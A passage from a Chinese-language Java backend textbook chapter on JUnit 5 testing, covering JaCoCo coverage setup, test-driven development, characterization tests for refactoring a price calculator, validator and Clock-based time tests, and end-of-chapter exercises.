**可能原因（Possible Causes）**：1. surefire 的 `argLine` 覆盖了 JaCoCo 设置的同名属性；2. 测试被跳 过（ `-DskipTests` ），没有生成执行数据；3. 设置了 `jacoco.skip=true` 。

**排查过程（Investigation）**：1. `missing execution data file` 说明测试 JVM 没有写出 `jacoco.exec` ，也就是代理没有挂上。2. 日志中 `argLine set to -javaagent:...` 仍然存在，说明 `prepare-agent` 正常设置了属性。3. 查看 pom.xml，发现 surefire 的 `<argLine>` 是写死的值，它优先 于 Maven 属性，JaCoCo 设置的 `argLine` 属性被忽略了。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**根本原因（Root Cause）**：JaCoCo 与 surefire 通过名为 `argLine` 的属性协作。在插件配置中写死 `<argLine>` ，等于把代理参数丢掉了。最危险的是 `check` 发现没有数据时选择“跳过”而不是失败，门 禁就这样悄无声息地失效了。

**修复（Fix）**：用 `@{...}` 引用 JaCoCo 设置的属性，再追加自己的参数：

**XML**

```
<argLine>@{argLine} -Xmx256m</argLine>
```

`@{argLine}` 是 surefire 的“延迟替换”语法：在测试真正启动时才取属性的值，此时 `prepare-agent` 已经执行过了。修改后报告和门禁都恢复了： `All coverage checks have been met.` **预防（Prevention）**：配置 surefire 的 `argLine` 时一律带上 `@{argLine}` ；在 CI 中检查覆盖率报告文 件是否存在；修改构建配置后，故意删掉一个测试，确认门禁仍然会失败。

### 48.14 TDD 简介：红 → 绿 → 重构 SHOULD KNOW

**测试驱动开发（Test-Driven Development，TDD）** 把顺序倒过来：**先写一个会失败的测试，再写刚好能** **让它通过的代码，然后在测试的保护下改善代码**，如此循环。

绿 Green 用最简单的代码让它通过

红 Red 重构 Refactor 写一个失败的测试 消除重复、改善命名

新需求：**下单送积分**——实付金额每满 1 元积 1 分，不足 1 元的部分不计；单笔订单最多 5000 分；金额为 null 或负数时拒绝。下面每一步的输出都来自作者的真实操作。

**第 1 轮**。先写测试：

**Java**

```
@Test
void should_give100Points_when_paid100() {
    assertEquals(100, calculator.pointsFor(new BigDecimal("100.00")));}
```

此时 `PointsCalculator` 还不存在，编译失败（ `cannot find symbol ... class PointsCalculator` ），编译 失败也算“红”。创建这个类，让 `pointsFor` 先 `return 0;` ，测试能运行了，结果是 `expected: <100> but` `was: <0>` 。**亲眼看到测试失败**很重要，它证明测试真的在检查东西。然后写最简单的实现 `return` `paidAmount.intValue();` ，测试变绿。

**第 2 轮**。加一个测试： `99.99` 元应得 99 分。它**直接通过了**，因为 `intValue()` 本来就会截掉小数。新测试 没有变红时要停下来想一想：是功能已经具备，还是测试写错了？这里是前者，这个测试作为“不足 1 元不 计”这条规则的文档保留下来。

**第 3 轮**。“单笔最多 5000 分”： `6000.00` 元应得 5000 分。红： `expected: <5000> but was: <6000>` 。 绿： `return Math.min(paidAmount.intValue(), 5000);` 。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 第 4 轮。边界值分析提醒我们： orders.total\_amount 是 DECIMAL(12,2) ，金额可能超过 int 的范围。测试 3000000000.00 元（30 亿）应得 5000 分。红：

\[ERROR\] PointsCalculatorTest.should\_notOverflow\_when\_amountIsHuge:30 expected: \<5000\> but was: \<-1294967296\>

### BigDecimal.intValue() 在超出范围时不会报错，而是像 (int) 强制转换一样丢掉高位（第 4 章），30 亿

### 变成了负数， Math.min 又把这个负数当成了结果。绿：先比较，再转换：

**Java**

if (paidAmount.compareTo(new BigDecimal("5000")) \>= 0) { return 5000; _// 先比较再转换，超大金额也不会溢出_

} return paidAmount.intValue();

### 第 5 轮。负数金额应被拒绝。红： Expected java.lang.IllegalArgumentException to be thrown, but

### nothing was thrown. 。绿：在方法开头加上参数检查。

### 重构。所有测试都是绿的，现在可以放心整理代码：把 5000 提取为常量，把 null 检查与负数检查合并，再 把 5 个测试方法合并为一个参数化表格（共 11 个用例，见配套源码 PointsCalculatorTest ），每一步都重 新运行测试。最终的实现：

**src/main/java/com/example/minimall/service/PointsCalculator.java** **Java**

public class PointsCalculator { static final int MAX\_POINTS\_PER\_ORDER = 5000;

 private static final BigDecimal MAX\_POINTS = BigDecimal.valueOf(MAX\_POINTS\_PER\_ORDER);

 public int pointsFor(BigDecimal paidAmount) { if (paidAmount == null \|\| paidAmount.signum() \< 0) {

 throw new IllegalArgumentException("实付金额不能为空或负数：" + paidAmount); }

 if (paidAmount.compareTo(MAX\_POINTS) \>= 0) { return MAX\_POINTS\_PER\_ORDER; _// 先比较再转换，超大金额也不会溢出_

 } return paidAmount.intValue(); _// 小于 5000，intValue 截断小数部分即可_

 } }

### 回头看，溢出这个 bug 是被“先写测试”逼出来的：写测试时你会主动思考边界，而写完代码再补测试时，

### 人往往只验证自己已经想到的情况。

### 开发者思维 TDD 什么时候合适，什么时候不合适？

### 合适：需求清楚、输入输出明确的业务逻辑，例如计算、校验、状态机、解析器；修复 bug 时，先写一 个能复现 bug 的失败测试，再修复，这个测试从此守住这个 bug。

### 不太合适：需求还在摸索的原型，界面与交互，以及你还不知道该怎么实现的技术探索（先写一个“探 针”程序弄清楚，扔掉，再用 TDD 正式实现）。

### TDD 不是信仰，而是一种工作节奏：小步前进、频繁验证、随时可以回到上一个绿色状态。即使你不严 格按 TDD 工作，“先看到测试失败一次”这条习惯也值得保留。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 48.15 测试保护重构：先写测试，再重构 MUST KNOW

## 48.15.1 待重构的旧代码

### 你接手了一个两年前写的 PriceCalculator ，没有测试，需求文档也找不到了。产品经理想调整满减规则，你

### 打开代码：

**PriceCalculator.java（重构前）** **Java**

public class PriceCalculator {

 public BigDecimal calculate(List\<CartItem\> items, BigDecimal rate) { BigDecimal total = new BigDecimal("0");

 if (items != null) {

| for |  |  (CartItem item : items) { |
| --- | --- | --- |
| if |  |  (item.quantity() \> 0) { |
|  total = total.add(item.unitPrice() |  |  |
|  .multiply( |  | new BigDecimal(item.quantity()))); |
|  }  | else { |  |
|  | throw | new IllegalArgumentException("数量必须大于 0"); |

 } }

 } else { throw new IllegalArgumentException("购物车为空");

 } if (rate != null) {

 if (rate.compareTo(new BigDecimal("1")) \< 0) { total = total.multiply(rate).setScale(2, RoundingMode.HALF\_UP);

 } }

 if (total.compareTo(new BigDecimal("500")) \>= 0) {

|  total = total.subtract( | new BigDecimal("60")); |
| --- | --- |
|  }  | else { |
|  total = total.subtract( | new BigDecimal("30")); |

 } }

 return total.setScale(2, RoundingMode.HALF\_UP); }

}

CartItem 是一个 record： record CartItem(BigDecimal unitPrice, int quantity) ，单价由后端从数据库 查询（第 6 章）。代码能工作，但问题不少：层层嵌套的 if/else、魔法数字 300、500、30、60、一个方法 做了所有事情。还有几处说不清是特性还是 bug：空购物车返回 0.00、折扣率大于 1 时被静默忽略、折扣率 为 0 时整单免费。

### 在动手之前，要先回答一个问题：改完之后，怎么证明行为没变？

## 48.15.2 第一步：写特征测试，锁定现有行为

### 特征测试（Characterization Test） 记录的是代码现在的行为，而不是“应该”的行为。它不判断对错，只 负责一件事：重构前后行为一致。

### 下面的演示在工程的一个副本中原地进行：被测类就叫 PriceCalculator ，测试类叫 PriceCalculatorTest ，

### 显示名为“PriceCalculator 特征测试”。配套源码把重构前的版本另存为 legacy.LegacyPriceCalculator ，

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 附带内容相同的 LegacyPriceCalculatorTest ，供你亲手练习一遍。测试如下：

**src/test/java/com/example/minimall/legacy/LegacyPriceCalculatorTest.java（节选）** **Java**

@ParameterizedTest(name = "\[{index}\] 小计 {0}，折扣率 {1} → 应付 {2}") @CsvSource(nullValues = "NONE", textBlock = """

 # 不打折：满减的两个门槛及其两侧

| 100.00, | NONE, | 100.00 |
| ---: | ---: | ---: |
| 299.99, | NONE, | 299.99 |
| 300.00, | NONE, | 270.00 |
| 499.99, | NONE, | 469.99 |
| 500.00, | NONE, | 440.00 |
|  # 打折：四舍五入、先打折再满减 |  |  |
| 100.00, | 0.85, | 85.00 |
| 19.99, | 0.95, | 18.99 |
| 0.05, | 0.90, | 0.05 |
| 333.33, | 0.90, | 270.00 |
| 600.00, | 0.80, | 450.00 |

 # 折扣率的边界，以及两个可疑的行为 100.00, 1.00, 100.00

 100.00, 1.20, 100.00 100.00, 0, 0.00

 """) void calculate(BigDecimal subtotal, BigDecimal rate, BigDecimal expected) {

 List\<CartItem\> items = List.of(new CartItem(subtotal, 1));

 assertEquals(expected, calculator.calculate(items, rate)); }

_// 另有 4 个 @Test：多件商品求小计、空购物车返回 0.00、_ _// 购物车为 null 抛出“购物车为空”、数量为 0 抛出“数量必须大于 0”_

### 每一行都有它的理由：前 5 行是两个门槛的边界； 19.99 × 0.95 = 18.9905 、 0.05 × 0.90 = 0.045 检查舍

### 入； 333.33 × 0.90 = 299.997 检查“先舍入再判断满减”； 600 × 0.80 = 480 检查“满减看折后金额”， 原价够 500，折后只够 300。最后两行是可疑的行为：这里不急着修，而是如实记录下来，加上注释，留给 后面的步骤处理。

### 期望值都是手工计算的。遇到算出来与代码结果不一致的情况，先搞清楚哪一方错了：特征测试的目标是“锁 定现状”，如果现状本身就是 bug，也要先记录，再单独处理。

## 48.15.3 第二步：确认安全网足够

17 个测试全部通过。但通过不代表足够：如果某个分支根本没有被测试，重构时改坏了它也不会有人知道。 用 JaCoCo 检查（先 mvn clean ，原因见下文），旧代码的 18 行、14 个分支全部覆盖。 作者还做了一个对照实验：去掉表格最后三行（折扣率 1.00、1.20、0）再测，行覆盖率仍然是 100%，但 if (rate.compareTo(new BigDecimal("1")) \< 0) 那一行变成了黄色，提示 1 of 2 branches missed. 。也就 是说，没有一个用例走过“折扣率不小于 1”的分支。只看行覆盖率会以为万无一失，分支覆盖率才暴露了这 个漏洞。

### 注意，JaCoCo 默认把执行数据追加到已有的 jacoco.exec 中。作者第一次做这个实验时没有先执行 clean ，上一次运行留下的数据混了进来，报告显示所有分支都覆盖了。对比覆盖率时，一定要用 mvn clean test 。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

## 48.15.4 第三步：小步重构，每一步都运行测试

### 重构按小步进行，每一步之后都运行特征测试：

1. 把计算拆成三个职责单一的私有方法：求小计、打折、满减。
2. 用一张从高到低排列的档位表 TIERS 代替嵌套的 if/else 和魔法数字。
3. 用卫语句代替“if 里套 if”， new BigDecimal(int) 换成 BigDecimal.valueOf 。
4. 把舍入模式提取为常量 ROUNDING 。

**PriceCalculator.java（重构后，行为不变）** **Java**

public class PriceCalculator { private static final RoundingMode ROUNDING = RoundingMode.HALF\_UP;

 _/\*\* 满减档位，必须按门槛从高到低排列。 \*/_ private static final List\<FullReduction\> TIERS = List.of( new FullReduction(new BigDecimal("500.00"), new BigDecimal("60.00")), new FullReduction(new BigDecimal("300.00"), new BigDecimal("30.00")));

 public BigDecimal calculate(List\<CartItem\> items, BigDecimal discountRate) { BigDecimal subtotal = subtotalOf(items);

 BigDecimal discounted = applyDiscount(subtotal, discountRate); return applyFullReduction(discounted).setScale(2, ROUNDING); }

| private |  | static BigDecimal | subtotalOf(List\<CartItem\> items) { |
| --- | --- | --- | --- |
| if |  |  (items == null) { |  |
|  |  | throw new | IllegalArgumentException("购物车为空"); |

 } BigDecimal subtotal = BigDecimal.ZERO;

 for (CartItem item : items) { if (item.quantity() \<= 0) {

 throw new IllegalArgumentException("数量必须大于 0"); }

 BigDecimal quantity = BigDecimal.valueOf(item.quantity()); subtotal = subtotal.add(item.unitPrice().multiply(quantity)); }

 return subtotal; }

 private static BigDecimal applyDiscount(BigDecimal amount, BigDecimal rate) { if (rate == null \|\| rate.compareTo(BigDecimal.ONE) \>= 0) { return amount; _// 保持旧行为：折扣率 \>= 1 时不打折_ }

 return amount.multiply(rate).setScale(2, ROUNDING); _// 折后立即精确到分_ }

 private static BigDecimal applyFullReduction(BigDecimal amount) { for (FullReduction tier : TIERS) {

 if (amount.compareTo(tier.threshold()) \>= 0) { return amount.subtract(tier.reduction());

 } }

 return amount; }

 private record FullReduction(BigDecimal threshold, BigDecimal reduction) { }

}

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 运行特征测试： Tests run: 17, Failures: 0, Errors: 0, Skipped: 0 。注意那些看起来“顺手就能改”的 地方都被刻意保留了：空购物车仍然返回 0.00，折扣率不小于 1 时仍然不打折，异常消息一个字都没改。重 构只改结构，不改行为。

## 48.15.5 测试抓住了一次“优化”

### 重构到一半，48.1.1 节那位同事的想法又冒了出来： applyDiscount 里的 setScale 看起来多余，“最后统 一舍入一次更干净”。于是把它改成了 return amount.multiply(rate); 。运行测试：

\[ERROR\] Tests run: 17, Failures: 1, Errors: 0, Skipped: 0, Time elapsed: 0.435 s \<\<\< FAILURE! -- in PriceCalculator 特征测试

\[ERROR\] com.example.minimall.service.PriceCalculatorTest.calculate(BigDecimal, BigDecimal, BigDecimal)\[9\] -- Time elapsed: 0.018 s \<\<\< FAILURE!

org.opentest4j.AssertionFailedError: expected: \<270.00\> but was: \<300.00\>

开启了显示名报告后，XML 中这个用例的名字是 calculate(BigDecimal, BigDecimal, BigDecimal)\[9\] 小计 333.33，折扣率 0.90 → 应付 270.00 ，一眼就能看出是“折后越过门槛”那一行。299.997 不再先舍入为 300.00，满减没有触发。撤销这处修改，测试恢复全绿。没有这条用例，这个改动会悄悄上线，变成 48.1.1 节的那次事故。

## 48.15.6 第四步：修改行为，另起一步

### 重构提交之后，再拿着那三处可疑行为去问产品经理。结论是三处都是 bug：空购物车不能结算；折扣率必 须在 (0, 1\] 之间，大于 1 和等于 0 都说明活动配置错了，应当报错，而不是静默忽略或整单免费。产品经理 还顺带提了一个要求：异常消息要带上具体的数值，方便排查。

### 修改行为要反过来做：先改测试，看它变红，再改代码让它变绿。作者先把测试改成新的期望（48.16.1 节的 最终版本），运行结果是 Tests run: 20, Failures: 7 ，失败信息与新需求一一对应，例如：

Expecting message to be: "购物车不能为空"

but was: "购物车为空"

... Expecting code to raise a throwable.

### 然后修改代码中的两个方法：

**PriceCalculator.java（最终版本，节选）** **Java**

private static BigDecimal subtotalOf(List\<CartItem\> items) { if (items == null \|\| items.isEmpty()) {

 throw new IllegalArgumentException("购物车不能为空"); }

 _// ……循环中的消息改为 "数量必须大于 0：" + item.quantity()，其余不变_ }

private static BigDecimal applyDiscount(BigDecimal amount, BigDecimal rate) { if (rate == null) {

 return amount; }

 if (rate.signum() \<= 0 \|\| rate.compareTo(BigDecimal.ONE) \> 0) { throw new IllegalArgumentException("折扣率必须在 (0, 1\] 之间：" + rate);

 }

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

 ` return amount.multiply(rate).setScale(2, ROUNDING);    `` //  `_每一步都精确到分_ }

再运行： `Tests run: 20, Failures: 0` 。整个过程可以概括为：

**读懂旧代码**

列出规则，标记可疑的行为

先不改任何代码

**写特征测试**

锁定现有行为，包括可疑的行为

全部通过，分支覆盖完整

**小步重构**

拆方法、档位表、卫语句，每一步都运行测试

提交：只改结构，不改行为

**确认可疑行为**

与产品经理确认哪些是 bug

另起一次提交

**修改行为**

先改测试看到红色，再改代码变成绿色

**开发者思维** **为什么重构和修改行为要分成两次提交？**

如果一次提交里既重写了结构，又改了三条业务规则，测试失败时你分不清是“重构改错了”还是“新 规则写错了”；代码评审的同事也很难判断每一处变化是否有意为之；上线后出了问题，想回滚其中一 部分也做不到。

分开之后，第一次提交的测试一个都没改，评审者只需确认“测试全绿”就能相信行为没变；第二次提 交中，测试的修改就是需求变化的清单，代码的修改与之一一对应。这也是第 55 章重构的基本纪律： **戴着“重构”的帽子时不加功能，戴着“加功能”的帽子时不重构。**

## 48.16 后端实战：PriceCalculator、OrderStatus、自定义校验器与时 间 MUST KNOW

### 48.16.1 PriceCalculator：满减、折扣与四舍五入

最终版的 `PriceCalculatorTest` 用 `@Nested` 分成两组：“满减、折扣与四舍五入”包含 48.9.3 节那张 11 行 的表格和一个多件商品的测试；“非法输入”覆盖新的拒绝规则。外层还有 48.8.4 节带 `@Tag("slow")` 的大 购物车测试。

`src/test/java/com/example/minimall/service/PriceCalculatorTest.java`**（节选）** **Java**

`@Nested` `@DisplayName("`非法输入`")`

```
class InvalidInput {
```

 `@ParameterizedTest(name = "`购物车为`  {0}") ` `@NullAndEmptySource`

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

 void should\_reject\_when\_cartIsNullOrEmpty(List\<CartItem\> items) { assertThatThrownBy(() -\> calculator.calculate(items, null))

 .isInstanceOf(IllegalArgumentException.class) .hasMessage("购物车不能为空");

 }

 @ParameterizedTest(name = "数量 {0}") @ValueSource(ints = {0, -1})

 void should\_reject\_when\_quantityNotPositive(int quantity) { List\<CartItem\> items = List.of(new CartItem(new BigDecimal("10.00"), quantity));

 assertThatThrownBy(() -\> calculator.calculate(items, null)) .isInstanceOf(IllegalArgumentException.class)

 .hasMessage("数量必须大于 0：" + quantity); }

 @ParameterizedTest(name = "折扣率 {0}") @ValueSource(strings = {"0", "-0.10", "1.01"})

 void should\_reject\_when\_rateOutOfRange(BigDecimal rate) { assertThatThrownBy(() -\> calculator.calculate(oneItem(BigDecimal.TEN), rate)) .isInstanceOf(IllegalArgumentException.class)

 .hasMessageStartingWith("折扣率必须在 (0, 1\] 之间"); }

}

### 折扣率的三个非法值正好是两个边界的外侧和“0 折”： 0 、 -0.10 、 1.01 ；而 1.00 是合法的上边界，在

### 规则表中。运行结果（节选）：

\[INFO\] Running PriceCalculator 应付金额 \[INFO\] Running 非法输入

\[INFO\] Tests run: 8, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.023 s -- in 非法输入 \[INFO\] Running 满减、折扣与四舍五入

\[INFO\] Tests run: 12, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.028 s -- in 满减、折扣与四舍五入

### “非法输入”实际有 7 个用例，控制台显示的 8 个中包含外层的大购物车测试（48.8.2 节解释过这种统计方

### 式）。

## 48.16.2 OrderStatus：36 种状态组合

48.9 节已经展示了 OrderStatusTest 的主要代码： @MethodSource 生成的 36 种组合、 @EnumSource 的终态 与“不可取消”、 @ValueSource 与 @NullAndEmptySource 的解析规则。运行结果是 Tests run: 53 （36 + 3 + 5 + 1 + 3 + 4 + 1）。XML 报告中的每个名字都是一条可读的规则，例如 REFUNDED -\> PAID，允许： false 。将来有人在 canTransitionTo 中误加一条“已退款可以重新支付”，这一行会立刻变红。配合

### 48.8.2 节的 OrderTest ，状态机的“规则”和订单实体的“入口唯一、异常带错误码”就都被锁住了。

## 48.16.3 自定义校验器：@Phone

### 第 34 章的 @Phone 由注解和 PhoneValidator 两部分组成，测试也分两层：

**src/test/java/com/example/minimall/validation/PhoneValidatorTest.java（节选）** **Java**

private final PhoneValidator validator = new PhoneValidator();

@ParameterizedTest(name = "合法：{0}") @NullSource _// null 交给 @NotBlank 决定_

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

@ValueSource(strings = {"13812341234", "19900000000", "15000000000"}) void should\_accept(String phone) {

 assertTrue(validator.isValid(phone, null)); }

@ParameterizedTest(name = "非法：\[{0}\]") @EmptySource

@ValueSource(strings = {" ", "1381234123", "138123412345", "12812341234", "23812341234", "1381234123a", "+8613812341234"})

void should\_reject(String phone) { assertFalse(validator.isValid(phone, null));

}

### 第一层直接调用 isValid ：校验器就是一个普通类， new 出来即可， ConstraintValidatorContext 用不到时 传 null 。非法用例覆盖了 10 位、12 位、第二位为 2、首位不是 1、含字母、带国际区号几种情况。这一层 最快，适合穷举格式规则。

### 第二层通过真正的 Bean Validation 运行（48.6.3 节的 PhoneConstraintTest ）：

**Java**

record RegisterForm(@Phone String phone) { }

Set\<ConstraintViolation\<RegisterForm\>\> violations = validator.validate(new RegisterForm("123"));

assertThat(violations).singleElement().satisfies(v -\> { assertThat(v.getPropertyPath()).hasToString("phone");

 assertThat(v.getMessage()).isEqualTo("手机号格式不正确"); });

### 它验证的是第一层测不到的东西：注解有没有 @Retention(RUNTIME) 、 message 、 groups 、 payload 是否齐 全、错误消息和属性路径是否正确。第 34 章的调试训练中“注解一用就 500，提示 HV000074”这类定义 错误，在这一层的 mvn test 中就会暴露。运行结果：

\[INFO\] Running @Phone 与 Bean Validation 集成 09:25:56.857 \[main\] INFO org.hibernate.validator.internal.util.Version -- HV000001: Hibernate Validator 8.0.3.Final

\[INFO\] Tests run: 2, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 1.220 s -- in @Phone 与 Bean Validation 集成

\[INFO\] Running PhoneValidator 手机号规则 \[INFO\] Tests run: 12, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.023 s

 -- in PhoneValidator 手机号规则

### 两层的耗时对比很能说明问题：12 个直接调用的用例共 0.023 秒，2 个经过 Bean Validation 的用例共

### 1.220 秒，大部分时间花在初始化 Hibernate Validator 上。所以格式规则在第一层穷举，第二层只放少量 “集成是否正确”的用例。

## 48.16.4 与时间有关的代码：注入 Clock

### 订单下单 30 分钟内未支付即超时（第 13 章）。规则本身很简单，难点在于“现在”是会变的。正确的写法 是把 Clock 注入进来（第 13 章 13.11.6 节）：

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

**src/main/java/com/example/minimall/service/PaymentTimeoutPolicy.java** **Java**

public class PaymentTimeoutPolicy { public static final Duration PAY\_TIMEOUT = Duration.ofMinutes(30);

 private final Clock clock;

 public PaymentTimeoutPolicy(Clock clock) { this.clock = Objects.requireNonNull(clock, "clock");

 }

 _/\*\* 到达截止时刻即超时：now \>= createdAt + 30 分钟。createdAt 为 UTC。 \*/_ public boolean isExpired(LocalDateTime createdAt) {

 return !LocalDateTime.now(clock).isBefore(createdAt.plus(PAY\_TIMEOUT)); }

 _/\*\* 剩余支付时间，超时后返回 0，不返回负数。 \*/_ public Duration remaining(LocalDateTime createdAt) {

 LocalDateTime deadline = createdAt.plus(PAY\_TIMEOUT); Duration left = Duration.between(LocalDateTime.now(clock), deadline);

 return left.isNegative() ? Duration.ZERO : left; }

}

**src/test/java/com/example/minimall/service/PaymentTimeoutPolicyTest.java（节选）** **Java**

_/\*\* 下单时刻：2026-03-15 08:00:00（UTC）。 \*/_ private static final LocalDateTime CREATED\_AT = LocalDateTime.of(2026, 3, 15, 8, 0); private static final Instant CREATED = CREATED\_AT.toInstant(ZoneOffset.UTC);

@ParameterizedTest(name = "下单后 {0}：超时 = {1}，剩余 {2}") @CsvSource({

 "PT0S, false, PT30M", "PT29M59S, false, PT1S",

 "PT30M, true, PT0S", "PT45M, true, PT0S"

}) void should\_judgeTimeout\_byFixedClock(Duration elapsed, boolean expired,

 Duration remaining) { Clock clock = Clock.fixed(CREATED.plus(elapsed), ZoneOffset.UTC);

 PaymentTimeoutPolicy policy = new PaymentTimeoutPolicy(clock);

 assertEquals(expired, policy.isExpired(CREATED\_AT)); assertEquals(remaining, policy.remaining(CREATED\_AT));

}

### Clock.fixed 把“现在”钉在下单后 0 秒、29 分 59 秒、30 分钟、45 分钟这四个时刻，边界两侧一个不

### 落； Duration 参数直接用 ISO-8601 字符串表示。测试不需要真的等 30 分钟，在任何时间、任何时区运 行，结果都一样： Tests run: 4, Failures: 0 。生产代码中， Clock 由第 30 章的 Clock Bean 注入 Clock.systemUTC() 。

### 调试训练 超时测试时好时坏

### 现象（Symptom）：旧版的超时规则直接调用 LocalDateTime.now() 。为了测试“离截止还差一点点 时不算超时”，同事这样写：

**Java**

_// 旧版：public boolean isExpired(LocalDateTime createdAt) {_ _// return !LocalDateTime.now().isBefore(createdAt.plus(PAY\_TIMEOUT)); }_

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

@RepeatedTest(1000) void should\_notExpire\_justBeforeDeadline() {

 _// 下单时间 = 30 分钟前再往后挪 0.2 毫秒：离截止还差 0.2 毫秒_ LocalDateTime createdAt = LocalDateTime.now().minusMinutes(30).plusNanos(200\_000);

 assertFalse(policy.isExpired(createdAt)); }

单独运行一次几乎总是绿的，CI 上却隔三岔五地红一次，重跑又好了。 **错误信息（Error Message）**：作者用 @RepeatedTest(1000) 连续运行了三轮，失败次数分别是 9、 19、7 次。第一轮的报告（节选）：

\[ERROR\] Tests run: 1000, Failures: 9, Errors: 0, Skipped: 0, Time elapsed: 1.696 s \<\<\< FAILURE! -- in com.example.minimall.service.NaiveTimeoutPolicyTest

\[ERROR\] com.example.minimall.service.NaiveTimeoutPolicyTest .should\_notExpire\_justBeforeDeadline()\[29\] -- Time elapsed: 0.024 s \<\<\< FAILURE! org.opentest4j.AssertionFailedError: expected: \<false\> but was: \<true\>

失败的是第 29、44、55、279、323、595、604、654、786 次，没有规律。 **可能原因（Possible Causes）**：1. 测试和被测代码各自调用了一次 now() ，两次调用之间的时间差不 固定；2. 依赖 JVM 默认时区；3. 测试中写死了日期；4. 依赖随机数或执行速度。 **排查过程（Investigation）**：1. “重跑就好”的测试首先怀疑时间、随机数、并发和执行顺序。2. 用 @RepeatedTest 放大问题，把偶发变成必现。3. 阅读代码：测试先取一次 now() ，被测方法再取一次； 只要两次之间经过了 0.2 毫秒以上（类加载、JIT 编译、GC、线程调度都可能造成），截止时刻就已经 过去了。4. 作者顺便复现了另外两种同源问题：一个在“北京时间 2026 年 11 月 11 日全天有效”的优 惠券测试，写测试的那天通过，作者在 11 月 2 日运行时失败；一个用

LocalDateTime.now(ZoneOffset.UTC) 构造有效期、而被测代码用 LocalDateTime.now() 判断的测试， 在 -Duser.timezone=Asia/Shanghai 下失败、在 -Duser.timezone=UTC 下通过，失败信息都是 expected: \<true\> but was: \<false\> 。

**根本原因（Root Cause）**：被测代码从系统中直接读取“现在”，测试无法控制它。结果取决于运行的 那一刻、那台机器的时区和执行速度，违反了 FIRST 中的 Repeatable。

**修复（Fix）**：不要试图在测试中“留出余量”（比如改成差 1 秒），那只是降低了失败概率。正确的做 法是像 PaymentTimeoutPolicy 那样通过构造器注入 Clock ，测试中用 Clock.fixed 固定时间：

**Java**

Clock clock = Clock.fixed(CREATED.plus(Duration.ofMinutes(29).plusSeconds(59)), ZoneOffset.UTC);

assertFalse(new PaymentTimeoutPolicy(clock).isExpired(CREATED\_AT));

**预防（Prevention）**：业务代码中禁止无参的 now() ，写进代码评审清单；所有“当前时间”都来自注 入的 Clock ；测试中出现 now() 时要格外警惕；让本地与 CI 的测试 JVM 使用相同的时区（CI 的 runner 通常是 UTC，本地可以用 -Duser.timezone=UTC 重现，见第 53 章面试题 Q9），但这只是第二 道防线。随机数、UUID、外部服务同理：凡是不受测试控制的输入，都要通过接口注入（第 49 章）。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 48.17 本章练习

### 一、概念题

**练习 48-1**　判断下面五个 MiniMall 场景各自最适合用哪种测试（单元、集成、端到端）来保护，并说明理 由：（1）满减与折扣的金额计算；（2） `OrderMapper` 中按用户、状态分页查询订单的 SQL；（3）下单接口 在 `quantity` 为 0 时返回 400 和字段错误；（4）“注册 → 登录 → 下单 → 支付回调 → 查询订单状态”的 完整流程；（5）商品详情缓存写入 Redis 后， `LocalDateTime` 字段能否被正确读回。

**练习 48-2**　下面是一位同学写的测试的描述，请逐条指出它违反了 FIRST 中的哪一条，并给出改法：（1） 测试开头 `Thread.sleep(3000)` ，“等数据准备好”；（2） `testPay` 使用 `testCreateOrder` 创建并保存在静 态变量中的订单；（3）断言“今天创建的订单数为 1”，今天取自 `LocalDate.now()` ；（4）测试把计算结 果打印出来，没有断言；（5）项目上线前一周才集中补写测试。

**练习 48-3**　一个 Spring Boot 3.5 项目中，有人写了 `import org.junit.Test;` 的测试类，项目里也恰好通 过某个旧依赖带进了 JUnit 4。为什么这个测试不会运行， `mvn test` 却显示成功？JUnit Vintage 是用来解决 什么问题的？新项目应该怎么做？

**练习 48-4**　为什么 `@BeforeAll` 方法默认必须是 `static` ？ `@TestInstance(TestInstance.Lifecycle.PER_CLASS)` 能解决什么问题，又会带来什么风险？ **练习 48-5**　“我们的覆盖率已经 100% 了，所以测试是充分的。”这句话错在哪里？请用行覆盖率与分支 覆盖率的区别，以及“没有断言的测试”各举一个例子说明。

### 二、代码阅读题

**练习 48-6**　写出运行下面测试类时的完整输出顺序。

**Java**

```
class OrderFlowTest {    @BeforeAll
    static void initAll() { System.out.println("A"); }    @BeforeEach
    void init() { System.out.println("B"); }    @Test
    void created() { System.out.println("C"); }    @Nested
    class WhenPaid {        @BeforeEach
        void pay() { System.out.println("D"); }        @Test
        void ship() { System.out.println("E"); }    }
    @AfterEach
    void tearDown() { System.out.println("F"); }
}
```

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 练习 48-7　discount 是 CouponCalculator.discountOf 的返回值，实际为 30.00 。下面四个断言，哪些 通过、哪些失败？失败的那个会输出什么？

**Java**

assertEquals(new BigDecimal("30"), discount); _// (1)_ assertEquals(0, new BigDecimal("30").compareTo(discount)); _// (2)_

assertThat(discount).isEqualByComparingTo("30"); _// (3)_ assertThat(discount).isEqualTo("30.00"); _// (4)_

### 练习 48-8　下面的参数化测试会执行几次？每次 code 和 expected 分别是什么值？

**Java**

@ParameterizedTest @CsvSource(nullValues = "N/A", value = {

 "PAID, true", "'', false",

 ", false", "N/A, false",

 "' paid ', true" })

void parse(String code, boolean expected) { ... }

### 练习 48-9　keyboard 是库存为 10 的商品。分别考虑两种错误的修改：（1） decreaseStock 中“库存不 足”的检查被人误删了；（2）检查条件 quantity \> stock 被误写成 quantity \>= stock 。每种情况下，下 面三个测试哪些会失败、哪些仍然通过？为什么？第（2）种情况说明还缺少什么测试？

**Java**

@Test void a() {

 try { keyboard.decreaseStock(11);

